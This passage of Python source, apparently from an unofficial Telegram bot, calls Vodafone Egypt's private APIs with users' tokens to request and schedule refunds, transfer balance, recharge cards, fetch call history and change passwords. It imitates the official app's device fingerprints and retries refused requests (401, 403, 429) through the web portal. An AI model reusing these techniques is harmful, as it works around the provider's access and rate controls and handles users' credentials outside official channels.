    """كود 2053 = الباقة مستهلكة: رفض نهائي من فودافون (نفس آلية بوت MoneyBack)."""
    return isinstance(body, dict) and str(body.get("code") or "").strip() == "2053"


def _moneyback_failure_reason(status: int, body: Any, raw: str) -> str:
    if isinstance(body, dict):
        for key in ("reason", "message", "error_description", "error", "detail", "code"):
            value = body.get(key)
            if value:
                return str(value)[:180]
    return re.sub(r"\s+", " ", raw or "").strip()[:180] or f"HTTP {status}"


async def execute_moneyback(
    token: str,
    msisdn: str,
    service_id: str = "",
    *,
    idempotency_key: str = "",
    source: str = "app",
    is_transfer: bool = False,
) -> Dict[str, Any]:
    """
    POST /pom/productOrder (useCase=MONEYBACK) بالـ Body الحقيقي.
    بيجرّب App الأول، ولو 403/5xx بيجرّب بوابة الويب بنفس الـ Body.
    نفس آلية بوت MoneyBack: بيدعم استرجاع الباقات واسترجاع التحويلات،
    وبيفسّر كود 2053 (الباقة مستهلكة) كرفض نهائي من غير fallback.
    """
    enc_id = str(service_id or "").strip()
    if not enc_id and not is_transfer:
        return {"success": False, "message": "❌ مفيش EncProductID للطلب ده."}

    payload = build_moneyback_order_payload(msisdn, enc_id, is_transfer=is_transfer)
    app_headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": msisdn,
            "api-host": "ProductOrderingManagement",
            "useCase": "MONEYBACK",
            "api-version": "v2",
            "Idempotency-Key": idempotency_key or uuid.uuid4().hex,
        },
        fingerprint_msisdn=msisdn,
    )

    status, body, raw = await async_request(
        "POST",
        f"{VODAFONE_API}/pom/productOrder",
        headers=app_headers,
        json_body=payload,
        timeout=35,
    )
    used_source = "App"
    if moneyback_order_succeeded(status, body):
        return {
            "success": True,
            "message": "✅ تم تنفيذ استرجاع الماني باك بنجاح.",
            "state": str((body or {}).get("state") or ""),
            "status": status,
            "source": used_source,
        }

    # كود 2053: الباقة مستهلكة — رفض نهائي، مفيش فايدة من تجربة مسار تاني.
    if moneyback_is_consumed(body):
        return {
            "success": False,
            "code": "2053",
            "message": "⛔ الباقة مستهلكة ولا يمكن استردادها (كود 2053).",
            "status": status,
            "source": used_source,
        }

    # Fallback للويب عند رفض مسار التطبيق فقط (مش عند رفض البيانات نفسها).
    if status in (401, 403, 429) or status >= 500 or status <= 0:
        web_headers = build_web_headers(
            msisdn,
            token,
            lang="AR",
            referer="https://web.vodafone.com.eg/spa/balanceDetails",
            extra={
                "api-host": "ProductOrderingManagement",
                "useCase": "MONEYBACK",
                "Idempotency-Key": idempotency_key or uuid.uuid4().hex,
            },
        )
        status, body, raw = await async_request(
            "POST",
            f"{VODAFONE_WEB}/pom/productOrder",
            headers=web_headers,
            json_body=payload,
            timeout=35,
        )
        used_source = "Web"
        if moneyback_order_succeeded(status, body):
            return {
                "success": True,
                "message": "✅ تم تنفيذ استرجاع الماني باك بنجاح.",
                "state": str((body or {}).get("state") or ""),
                "status": status,
                "source": used_source,
            }
        if moneyback_is_consumed(body):
            return {
                "success": False,
                "code": "2053",
                "message": "⛔ الباقة مستهلكة ولا يمكن استردادها (كود 2053).",
                "status": status,
                "source": used_source,
            }

    return {
        "success": False,
        "message": f"❌ فشل الاسترجاع (كود {status}): {_moneyback_failure_reason(status, body, raw)}",
        "status": status,
        "source": used_source,
    }


_MB_REFUND_LOCKS: Dict[str, asyncio.Lock] = {}


def _mb_refund_lock(user_id: int, request_key: str) -> asyncio.Lock:
    """قفل per-request يمنع تنفيذ استرجاعين متزامنين لنفس الطلب."""
    key = f"{user_id}:{request_key}"
    lock = _MB_REFUND_LOCKS.get(key)
    if lock is None:
        lock = asyncio.Lock()
        _MB_REFUND_LOCKS[key] = lock
    return lock


async def perform_moneyback_refund(
    user_id: int,
    request_key: str,
    *,
    idempotency_key: str = "",
    allow_scheduled: bool = False,
) -> Dict[str, Any]:
    """
    POST /moneyback/requests/{id}/refund (داخليًا).
    Idempotent: لو الطلب REFUNDED بيرجّع نجاح من غير ما يبعت طلب جديد،
    وقفل per-request بيمنع الضغط المزدوج من إنه يبعت استرجاعين.
    """
    lock = _mb_refund_lock(user_id, request_key)
    async with lock:
        return await _perform_moneyback_refund_impl(
            user_id,
            request_key,
            idempotency_key=idempotency_key,
            allow_scheduled=allow_scheduled,
        )


async def _perform_moneyback_refund_impl(
    user_id: int,
    request_key: str,
    *,
    idempotency_key: str = "",
    allow_scheduled: bool = False,
) -> Dict[str, Any]:
    """
    POST /moneyback/requests/{id}/refund (داخليًا).
    Idempotent: لو الطلب REFUNDED بيرجّع نجاح من غير ما يبعت طلب جديد.
    """
    req = mb_get_request(user_id, request_key)
    if not req:
        return {"success": False, "message": "❌ الطلب غير موجود."}

    status = req.get("status")
    if status == MB_STATUS_REFUNDED:
        return {"success": True, "already": True, "message": "ℹ️ الطلب ده اتسترجع بالفعل."}
    if status == MB_STATUS_SCHEDULED and not allow_scheduled:
        return {
            "success": False,
            "message": "📅 الطلب محجوز. الغي الحجز الأول لو عايز تسترجع فورًا.",
        }
    if status not in (MB_STATUS_ELIGIBLE, MB_STATUS_SCHEDULED):
        info = get_moneyback_refund_status(user_id, request_key)
        return {"success": False, "message": f"❌ الطلب مش مؤهل حاليًا. {info.get('reason', '')}"}

    is_transfer = bool(req.get("is_transfer"))
    if not req.get("enc_product_id") and not is_transfer:
        return {"success": False, "message": "❌ فودافون مبعتتش EncProductID للطلب ده."}

    # نفس آلية بوت MoneyBack: الاسترجاع مسموح خلال 7 أيام من تاريخ العملية فقط.
    if not mb_within_window(req.get("event_date")):
        deadline = mb_window_deadline(req.get("event_date"))
        return {
            "success": False,
            "message": (
                "⌛ *انتهت مدة الاسترجاع*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"📅 تاريخ العملية: *{mb_format_12h_ar(req.get('event_date'))}*\n"
                f"⏰ آخر موعد: *{deadline.strftime('%Y-%m-%d %H:%M') if deadline else '—'}*\n"
                f"ℹ️ فودافون بتسمح بالاسترجاع خلال {MB_REFUND_WINDOW_DAYS} أيام من تاريخ العملية."
            ),
        }

    user = get_user(user_id)
    if not user:
        return {"success": False, "message": "🔐 سجّل الدخول الأول."}
    # حماية من تنفيذ استرجاع على رقم مختلف عن صاحب الطلب.
    if not _mb_same_msisdn(req.get("msisdn"), user["phone"]):
        return {
            "success": False,
            "message": "⚠️ الطلب ده تابع لرقم تاني. بدّل للرقم صاحبه الأول.",
        }
    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user

    # قفل الـ30 يوم: آخر استرجاع على نفس الخط لازم يعدّي عليه 30 يوم.
    cooldown = mb_refund_state(user_id, user["phone"])
    if cooldown.get("active"):
        return {
            "success": False,
            "message": (
                "⛔ *الاسترجاع مش متاح دلوقتي*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"📅 آخر استرجاع: *{mb_format_12h_ar(cooldown.get('last_at'))}*\n"
                f"⏳ باقي: *{cooldown.get('remaining_text')}*\n"
                f"✅ هتبقى مؤهل: *{mb_format_12h_ar(cooldown.get('next_at'))}*"
            ),
            "cooldown": cooldown,
        }

    # حد المبلغ: بنسأل فودافون عن المتاح؛ لو الطلب أكبر من المتاح منبعتش الطلب.
    bal = await get_moneyback_balance(user["access_token"], user["phone"])
    cap_available = bal.get("moneyback") if bal.get("success") else None
    amount = req.get("amount")
    if (
        isinstance(cap_available, (int, float))
        and isinstance(amount, (int, float))
        and amount > float(cap_available)
    ):
        return {
            "success": False,
            "message": (
                "💰 *قيمة الطلب أكبر من حد الاسترجاع*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"💵 قيمة الباقة: *{fmt_money(amount)}* ج.م\n"
                f"✅ المتاح من فودافون: *{fmt_money(cap_available)}* ج.م"
            ),
        }

    key = idempotency_key or f"MBRF-{user_id}-{request_key}-{uuid.uuid4().hex[:10]}"
    result = await execute_moneyback(
        user["access_token"],
        user["phone"],
        req.get("enc_product_id") or "",
        idempotency_key=key,
        source="app",
        is_transfer=is_transfer,
    )

    if result.get("success"):
        mb_set_request_status(
            user_id,
            request_key,
            MB_STATUS_REFUNDED,
            note=f"{result.get('source')} {result.get('state')}".strip(),
        )
        # نسجّل الاسترجاع محليًا فورًا حتى لو حركة فودافون اتأخرت،
        # عشان قفل الـ30 يوم يشتغل من نفس اللحظة.
        mb_upsert_refund(
            user_id,
            user["phone"],
            {
                "signed_amount": abs(float(req.get("amount") or 0)) or 1.0,
                "type": "Adjustment",
                "event_date": now_cairo().isoformat(timespec="seconds"),
                "description": req.get("description") or "استرجاع MoneyBack",
                "name_char": "BOT-SELFREFUND",
            },
            source=result.get("source") or "App",
        )
        mb_audit(
            user_id,
            "REFUND",
            request_key=request_key,
            status="SUCCESS",
            detail=(
                f"{mask_phone(user['phone'])} amount={req.get('amount')} "
                f"source={result.get('source')} state={result.get('state')}"
            ),
            idempotency_key=key,
        )
        log_action(user_id, "mb_exec", f"{request_key} {req.get('amount')}")
        ctx_pop(user_id, "dash")
        return {
            "success": True,
            "message": (
                "✅ *تم استرجاع الماني باك*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"💰 المبلغ: *{fmt_money(req.get('amount'))}* ج.م\n"
                f"🛰️ المسار: {result.get('source') or 'App'}"
            ),
        }

    mb_audit(
        user_id,
        "REFUND",
        request_key=request_key,
        status="FAILED",
        detail=f"{mask_phone(user['phone'])} {result.get('message', '')}",
        idempotency_key=key,
    )
    return {"success": False, "message": result.get("message", "❌ فشل الاسترجاع.")}


# ---------------------------- خدمة الحجز ----------------------------
def book_moneyback_refund(
    user_id: int,
    request_key: str,
    slot_key: str,
) -> Dict[str, Any]:
    """
    POST /moneyback/packages/{id}/refund-booking (داخليًا).
    الحجز محلي: البوت بينفّذ الاسترجاع الحقيقي في الميعاد المحدد.
    """
    req = mb_get_request(user_id, request_key)
    if not req:
        return {"success": False, "message": "❌ الطلب غير موجود."}
    if req.get("status") == MB_STATUS_SCHEDULED:
        return {"success": False, "message": "📅 الطلب محجوز بالفعل. تقدر تعدّل ميعاده من حجوزاتي."}

    cooldown = mb_refund_state(user_id, req.get("msisdn") or "")
    if cooldown.get("active"):
        return {
            "success": False,
            "message": (
                "⛔ *الحجز مش متاح قبل نهاية قفل الـ30 يوم*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"⏳ باقي: *{cooldown.get('remaining_text')}*\n"
                f"✅ أول موعد متاح: *{mb_format_12h_ar(cooldown.get('next_at'))}*"
            ),
            "cooldown": cooldown,
        }

    if req.get("status") != MB_STATUS_ELIGIBLE:
        info = get_moneyback_refund_status(user_id, request_key)
        return {"success": False, "message": f"❌ الطلب مش مؤهل للحجز. {info.get('reason', '')}"}

    slot_at = parse_moneyback_slot(slot_key)
    if not slot_at or slot_at <= now_cairo() + timedelta(minutes=5):
        return {"success": False, "message": "⏰ الموعد ده عدّى. اختار موعد تاني."}
    if cooldown.get("next_at") and slot_at < cooldown["next_at"]:
        return {
            "success": False,
            "message": (
                "⏰ الموعد ده قبل انتهاء قفل الـ30 يوم. "
                f"أول موعد متاح *{mb_format_12h_ar(cooldown.get('next_at'))}*."
            ),
        }

    # نفس آلية بوت MoneyBack: لازم الموعد يقع داخل مدة الاسترجاع (7 أيام).
    window_deadline = mb_window_deadline(req.get("event_date"))
    if not window_deadline or slot_at > window_deadline:
        return {
            "success": False,
            "message": (
                "⌛ *الموعد خارج مدة الاسترجاع*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"⏰ آخر موعد للاسترجاع: *{window_deadline.strftime('%Y-%m-%d %H:%M') if window_deadline else '—'}*\n"
                f"ℹ️ المدة المسموحة {MB_REFUND_WINDOW_DAYS} أيام من تاريخ العملية."
            ),
        }

    booking_id = f"MBB-{uuid.uuid4().hex[:8].upper()}"
    idem = f"MBBK-{user_id}-{request_key}-{slot_key}"
    now_iso = now_cairo().isoformat(timespec="seconds")

    try:
        with _DBSession() as conn:
            active = conn.execute(
                "SELECT id, scheduled_at FROM moneyback_bookings "
                "WHERE user_id = ? AND request_key = ? AND status IN ('SCHEDULED', 'EXECUTING')",
                (user_id, request_key),
            ).fetchone()
            if active:
                return {
                    "success": False,
                    "message": f"📅 فيه حجز نشط بالفعل في {mb_format_12h_ar(active['scheduled_at'])}.",
                }
            conn.execute(
                "INSERT INTO moneyback_bookings "
                "(id, user_id, request_key, msisdn, description, amount, scheduled_at, "
                " status, idempotency_key, created_at, updated_at, note) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, 'SCHEDULED', ?, ?, ?, '')",
                (
                    booking_id,
                    user_id,
                    request_key,
                    req.get("msisdn") or "",
                    (req.get("description") or "")[:180],
                    req.get("amount"),
                    slot_at.isoformat(timespec="minutes"),
                    idem,
                    now_iso,
                    now_iso,
                ),
            )
            moved = conn.execute(
                "UPDATE moneyback_requests SET status = ?, updated_at = ? "
                "WHERE user_id = ? AND request_key = ? AND status = ?",
                (MB_STATUS_SCHEDULED, now_iso, user_id, request_key, MB_STATUS_ELIGIBLE),
            )
            if moved.rowcount != 1:
                # الحالة اتغيرت في نفس اللحظة: نلغي الحجز كله (rollback).
                raise sqlite3.IntegrityError("request status changed during booking")
    except sqlite3.IntegrityError:
        return {"success": False, "message": "📅 الطلب محجوز بالفعل."}

    mb_audit(
        user_id,
        "BOOK",
        request_key=request_key,
        booking_id=booking_id,
        status="SUCCESS",
        detail=f"slot={slot_at.isoformat(timespec='minutes')} amount={req.get('amount')}",
        idempotency_key=idem,
    )
    log_action(user_id, "mb_book", f"{request_key} @ {slot_at.strftime('%Y-%m-%d %H:%M')}")
    return {
        "success": True,
        "booking_id": booking_id,
        "scheduled_at": slot_at,
        "message": (
            "✅ *تم حجز استرجاع الباقة*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🧾 الطلب: `{request_key}`\n"
            f"💰 المبلغ: *{fmt_money(req.get('amount'))}* ج.م\n"
            f"📅 الموعد: *{mb_format_12h_ar(slot_at)}*\n"
            "⚙️ البوت هينفّذ الاسترجاع تلقائيًا في الميعاد ده."
        ),
    }


def cancel_moneyback_booking(user_id: int, booking_id: str) -> Dict[str, Any]:
    """DELETE /moneyback/bookings/{id} (داخليًا)."""
    booking = mb_get_booking(user_id, booking_id)
    if not booking:
        return {"success": False, "message": "❌ الحجز غير موجود."}
    if booking.get("status") != "SCHEDULED":
        return {"success": False, "message": "❌ الحجز ده مش قابل للإلغاء دلوقتي."}

    now_iso = now_cairo().isoformat(timespec="seconds")
    with _DBSession() as conn:
        updated = conn.execute(
            "UPDATE moneyback_bookings SET status = 'CANCELLED', updated_at = ? "
            "WHERE id = ? AND user_id = ? AND status = 'SCHEDULED'",
            (now_iso, booking_id, user_id),
        )
        if updated.rowcount != 1:
            return {"success": False, "message": "❌ الحجز اتغيّر، حدّث الصفحة."}
        # رجّع الطلب لحالة ELIGIBLE لو لسه مش مسترجع.
        conn.execute(
            "UPDATE moneyback_requests SET status = ?, updated_at = ? "
            "WHERE user_id = ? AND request_key = ? AND status = ?",
            (
                MB_STATUS_ELIGIBLE,
                now_iso,
                user_id,
                booking["request_key"],
                MB_STATUS_SCHEDULED,
            ),
        )

    mb_audit(
        user_id,
        "CANCEL_BOOKING",
        request_key=booking["request_key"],
        booking_id=booking_id,
        status="SUCCESS",
        detail=f"was={booking.get('scheduled_at')}",
    )
    log_action(user_id, "mb_book_cancel", booking_id)
    return {"success": True, "message": "✅ تم إلغاء الحجز. الطلب رجع مؤهل للاسترجاع."}


def reschedule_moneyback_booking(
    user_id: int,
    booking_id: str,
    slot_key: str,
) -> Dict[str, Any]:
    booking = mb_get_booking(user_id, booking_id)
    if not booking:
        return {"success": False, "message": "❌ الحجز غير موجود."}
    if booking.get("status") != "SCHEDULED":
        return {"success": False, "message": "❌ الحجز ده مش قابل للتعديل دلوقتي."}
    slot_at = parse_moneyback_slot(slot_key)
    if not slot_at or slot_at <= now_cairo() + timedelta(minutes=5):
        return {"success": False, "message": "⏰ الموعد ده عدّى. اختار موعد تاني."}
    cooldown = mb_refund_state(user_id, booking.get("msisdn") or "")
    if cooldown.get("next_at") and slot_at < cooldown["next_at"]:
        return {
            "success": False,
            "message": (
                "⏰ الموعد ده قبل انتهاء قفل الـ30 يوم. "
                f"أول موعد متاح *{mb_format_12h_ar(cooldown.get('next_at'))}*."
            ),
        }

    req = mb_get_request(user_id, booking.get("request_key") or "")
    window_deadline = mb_window_deadline(req.get("event_date")) if req else None
    if req and (not window_deadline or slot_at > window_deadline):
        return {
            "success": False,
            "message": (
                "⌛ الموعد ده خارج مدة الاسترجاع. "
                f"آخر موعد: *{window_deadline.strftime('%Y-%m-%d %H:%M') if window_deadline else '—'}*."
            ),
        }

    with _DBSession() as conn:
        updated = conn.execute(
            "UPDATE moneyback_bookings SET scheduled_at = ?, updated_at = ? "
            "WHERE id = ? AND user_id = ? AND status = 'SCHEDULED'",
            (slot_at.isoformat(timespec="minutes"), now_cairo().isoformat(timespec="seconds"), booking_id, user_id),
        )
        if updated.rowcount != 1:
            return {"success": False, "message": "❌ الحجز اتغيّر، حدّث الصفحة."}

    mb_audit(
        user_id,
        "RESCHEDULE_BOOKING",
        request_key=booking["request_key"],
        booking_id=booking_id,
        status="SUCCESS",
        detail=f"new={slot_at.isoformat(timespec='minutes')}",
    )
    log_action(user_id, "mb_book_edit", f"{booking_id} @ {slot_at.strftime('%Y-%m-%d %H:%M')}")
    return {
        "success": True,
        "message": f"✅ تم تعديل الموعد إلى *{mb_format_12h_ar(slot_at)}*.",
    }


# ==============================================================================
#  4.5  تحويل الرصيد (مع OTP)
# ==============================================================================
async def send_transfer_request(token: str, sender: str, receiver: str, amount: float) -> Dict[str, Any]:
    """إرسال طلب تحويل رصيد — الخطوة الأولى (بيتبعت OTP)."""
    url = f"{VODAFONE_WEB}/verser/send"
    headers = build_web_headers(sender, token, lang="AR")
    payload = {
        "characteristicValues": [
            {"key": "receiverMSISDN", "value": receiver},
            {"key": "receiverAmount", "value": str(amount)},
        ],
        "useCase": "BalanceTransfer",
        "userId": sender,
        "userType": "private",
        "language": "ar",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202):
        return {
            "success": True,
            "message": "✅ تم إرسال الطلب. هيوصلك كود تحقق (OTP) على خطك.",
            "raw": data,
        }
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return {"success": False, "message": f"❌ فشل إرسال التحويل (كود {status}) {reason[:150]}"}


async def verify_and_complete_transfer(
    token: str, sender: str, receiver: str, amount: float, otp: str
) -> Dict[str, Any]:
    """تأكيد تحويل الرصيد بكود OTP."""
    url = f"{VODAFONE_WEB}/verser/confirm"
    headers = build_web_headers(sender, token, lang="AR")
    payload = {
        "characteristicValues": [
            {"key": "receiverMSISDN", "value": receiver},
            {"key": "receiverAmount", "value": str(amount)},
            {"key": "otp", "value": str(otp)},
        ],
        "useCase": "BalanceTransfer",
        "userId": sender,
        "userType": "private",
        "language": "ar",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202):
        return {"success": True, "message": f"✅ تم تحويل {amount} جنيه لـ {receiver} بنجاح 🎉"}
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return {"success": False, "message": f"❌ فشل تأكيد التحويل (كود {status}) {reason[:150]}"}


async def transfer_flex(token: str, sender: str, receiver: str, amount: float) -> Dict[str, Any]:
    """تحويل فليكس بين الخطوط."""
    url = f"{VODAFONE_API}/pbm/prepayBalanceManagement/v4/transferBalance"
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": sender,
            "api-host": "PrepayBalanceManagement",
            "useCase": "flexTransfer",
            "api-version": "v4",
        },
        fingerprint_msisdn=sender,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "transferBalance": {
            "amount": {"amount": amount, "units": "FLEX"},
            "receiver": {"id": receiver, "name": "MSISDN"},
            "sender": {"id": sender, "name": "MSISDN"},
            "transferType": "flexTransfer",
        },
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202):
        return {"success": True, "message": f"✅ تم تحويل {amount} فليكس لـ {receiver}."}
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return {"success": False, "message": f"❌ فشل تحويل الفليكس (كود {status}) {reason[:150]}"}


# ==============================================================================
#  4.6  شحن الكارت
# ==============================================================================
async def recharge_card_api(token: str, msisdn: str, card_number: str, target_phone: Optional[str] = None) -> Dict[str, Any]:
    """شحن كارت فكة/شحن لرقم."""
    target_phone = target_phone or msisdn
    if not card_number.isdigit():
        return {"success": False, "message": "❌ رقم الكارت لازم يكون أرقام بس."}

    url = f"{VODAFONE_WEB}/paymentmng/payment"
    headers = build_web_headers(msisdn, token, lang="AR")
    payload = {
        "payer": {"id": target_phone},
        "paymentItem": [{"item": {"@referredType": "RechargeScratchCard"}}],
        "paymentMethod": {"id": card_number, "@type": "Voucher"},
        "channel": {
            "characteristics": [{"name": "digitalId", "value": get_sticky_fingerprint(msisdn)["digital_id"]}]
        },
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=40)
    if status in (200, 201, 202):
        return {"success": True, "message": f"✅ تم شحن الكارت للرقم {target_phone} بنجاح 🎉"}
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return {"success": False, "message": f"❌ فشل الشحن (كود {status}) {reason[:150]}"}


# ==============================================================================
#  4.7  شراء كارت فكة / مارد
# ==============================================================================
async def purchase_card_with_token(phone: str, token: str, card_id: str) -> Tuple[bool, str]:
    """شراء كارت فكة أو مارد بخصم من الرصيد."""
    url = f"{VODAFONE_API}/pom/productOrder"
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "FakkaAndMaredProduct",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "product": {
                    "id": card_id,
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "FakkaAndMared",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202):
        return True, f"✅ تم شراء {CARD_NAMES.get(card_id, card_id)} بنجاح 🎉"
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return False, f"❌ فشل الشراء (كود {status}) {reason[:150]}"


# ==============================================================================
#  4.8  سجل المكالمات (30 يوم)
# ==============================================================================
async def get_call_history(token: str, msisdn: str, days_back: int = 30) -> Dict[str, Any]:
    """
    سجل المكالمات VIP لآخر N يوم، بنفس عقد السكربتات المرفقة:
    @type=ConsumptionDetails + usageSpecification.id=National + Voice/VideoCall + type=CALL.
    App أولاً، ثم Web fallback، بدون تسجيل دخول بكلمة مرور وبدون حقول مخترعة.
    """
    end_ts = int(now_cairo().timestamp() * 1000)
    start_ts = int((now_cairo() - timedelta(days=days_back)).timestamp() * 1000)
    params = {
        "relatedParty.id": msisdn,
        "@type": "ConsumptionDetails",
        "usageSpecification.id": "National",
        "$.type[0]": "Voice",
        "$.type[1]": "VideoCall",
        "validFor.startDateTime": start_ts,
        "validFor.endDateTime": end_ts,
    }

    app_headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": msisdn,
            "api-host": "usageConsumptionHost",
            "useCase": "ConsumptionDetails",
            "api-version": "v2",
        },
        fingerprint_msisdn=msisdn,
    )
    web_headers = build_web_headers(
        msisdn,
        token,
        lang="AR",
        referer="https://web.vodafone.com.eg/spa/call-details",
        extra={
            "clientId": "WebsiteConsumer",
            "api_id": "WEB",
            "useCase": "ConsumptionDetails",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
        },
    )

    data: Any = []
    used_source = "App"
    status, data, raw = await async_request(
        "GET", f"{VODAFONE_API}/usagemng/usage", params=params, headers=app_headers, timeout=30
    )
    if status != 200 or not isinstance(data, list):
        web_params = dict(params)
        web_params["until"] = ""
        web_params["limit"] = 100
        status, data, raw = await async_request(
            "GET", f"{VODAFONE_WEB}/usagemng/usage", params=web_params, headers=web_headers, timeout=30
        )
        used_source = "Web"
    if status != 200:
        return {"success": False, "message": f"فشل جلب سجل المكالمات (كود {status})"}
    if isinstance(data, dict):
        for key in ("usage", "data", "items", "entries", "usageList"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if not isinstance(data, list):
        return {"success": False, "message": "فشل جلب سجل المكالمات: رد غير متوقع"}

    def char_value(call: Dict[str, Any], name: str, default: Any = "") -> Any:
        for ch in call.get("usageCharacteristic") or []:
            if isinstance(ch, dict) and ch.get("name") == name:
                return ch.get("value", default)
        for ch in call.get("characteristic") or []:
            if isinstance(ch, dict) and ch.get("name") == name:
                return ch.get("value", default)
        return default

    def as_float(value: Any, default: float = 0.0) -> float:
        try:
            return float(value)
        except (TypeError, ValueError):
            return default

    def parse_call_date(raw_value: Any) -> str:
        text = str(raw_value or "").strip()
        if not text:
            return "—"
        clean = text.replace("Z", "+00:00")
        try:
            dt = datetime.fromisoformat(clean)
            return dt.strftime("%Y-%m-%d %H:%M")
        except ValueError:
            pass
        for fmt in ("%Y-%m-%dT%H:%M:%S.%fZ", "%Y-%m-%dT%H:%M:%SZ", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%d %H:%M:%S"):
            try:
                dt = datetime.strptime(text, fmt)
                return dt.strftime("%Y-%m-%d %H:%M")
            except ValueError:
                continue
        return text[:16]

    calls: List[Dict[str, Any]] = []
    seen = set()
    for call in data:
        if not isinstance(call, dict):
            continue
        # نفس السكربتات المرفقة: المكالمات الحقيقية type == "CALL".
        if str(call.get("type") or "").upper() != "CALL":
            continue

        number = str(
            char_value(call, "dialedNumber")
            or call.get("dialedNumber")
            or call.get("calledNumber")
            or call.get("destinationNumber")
            or "غير معروف"
        )
        duration_seconds = int(as_float(char_value(call, "quantity", call.get("quantity", 0)), 0))
        # التكلفة فقط إذا أرسلتها فودافون؛ لا نخترعها.
        cost_value = None
        for cost_key in ("cost", "price", "amount"):
            raw_cost = char_value(call, cost_key, None)
            if raw_cost is not None:
                cost_value = as_float(raw_cost, 0.0)
                break
        if cost_value is None:
            rated = call.get("ratedProductUsage") if isinstance(call.get("ratedProductUsage"), list) else []
            if rated and isinstance(rated[0], dict) and rated[0].get("taxIncludedRatingAmount") is not None:
                cost_value = as_float(rated[0].get("taxIncludedRatingAmount"), 0.0)

        date_raw = call.get("date") or call.get("startDateTime") or call.get("startDate") or ""
        item = {
            "number": number,
            "duration_seconds": duration_seconds,
            "date": parse_call_date(date_raw),
            "date_raw": str(date_raw),
            "type": str(call.get("type") or "CALL"),
            "call_type": str(
                char_value(call, "callType", char_value(call, "callDirection", call.get("callType") or "")) or ""
            ),
            "cost": cost_value,
        }
        dedupe_key = (item["number"], item["date_raw"], item["duration_seconds"], item["cost"])
        if dedupe_key in seen:
            continue
        seen.add(dedupe_key)
        calls.append(item)

    calls.sort(key=lambda c: c.get("date_raw") or c.get("date") or "", reverse=True)
    total_duration = sum(int(c.get("duration_seconds") or 0) for c in calls)
    costs = [float(c["cost"]) for c in calls if isinstance(c.get("cost"), (int, float))]
    total_cost = round(sum(costs), 2)
    count = len(calls)
    return {
        "success": True,
        "calls": calls,
        "total_calls": count,
        "total_duration_seconds": total_duration,
        "total_cost": total_cost,
        "average_duration_seconds": int(total_duration / count) if count else 0,
        "average_cost": round(total_cost / len(costs), 2) if costs else None,
        "source": used_source,
    }


def format_call_duration(duration_seconds: Any) -> str:
    """مدة المكالمة عربيًا: ساعة/دقيقة/ثانية، بدون كسور مزعجة."""
    try:
        total = max(0, int(float(duration_seconds)))
    except (TypeError, ValueError):
        total = 0
    if total == 0:
        return "0 ثانية"
    hours = total // 3600
    minutes = (total % 3600) // 60
    seconds = total % 60
    parts = []
    if hours:
        parts.append(f"{hours} ساعة")
    if minutes:
        parts.append(f"{minutes} دقيقة")
    if seconds:
        parts.append(f"{seconds} ثانية")
    return " ".join(parts)


# ==============================================================================
#  4.9  تغيير كلمة المرور
# ==============================================================================
async def change_password_api(phone: str, current_password: str, new_password: str, token: str) -> Dict[str, Any]:
    """تغيير كلمة مرور Ana Vodafone."""
    url = f"{VODAFONE_API}/sam/serviceAccountManagement/v1/serviceAccount"
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-version": "v2",
            "Content-Type": "application/json",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "customerAccount": {
            "authentication": {"newPassword": new_password, "password": current_password}
        },
        "resources": [{"IDs": [{"value": phone}], "resourceType": "MSISDN"}],
        "@type": "userPrefsUpdate",
    }
    status, data, raw = await async_request("PATCH", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 204):
        return {"success": True, "message": "✅ تم تغيير كلمة المرور بنجاح 🔐"}
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return {"success": False, "message": f"❌ فشل تغيير الباسورد (كود {status}) {reason[:150]}"}


# ==============================================================================
#  4.10  إيقاف / تعليق الخط
# ==============================================================================
async def stop_line(phone: str, password: str, national_id: str) -> Dict[str, Any]:
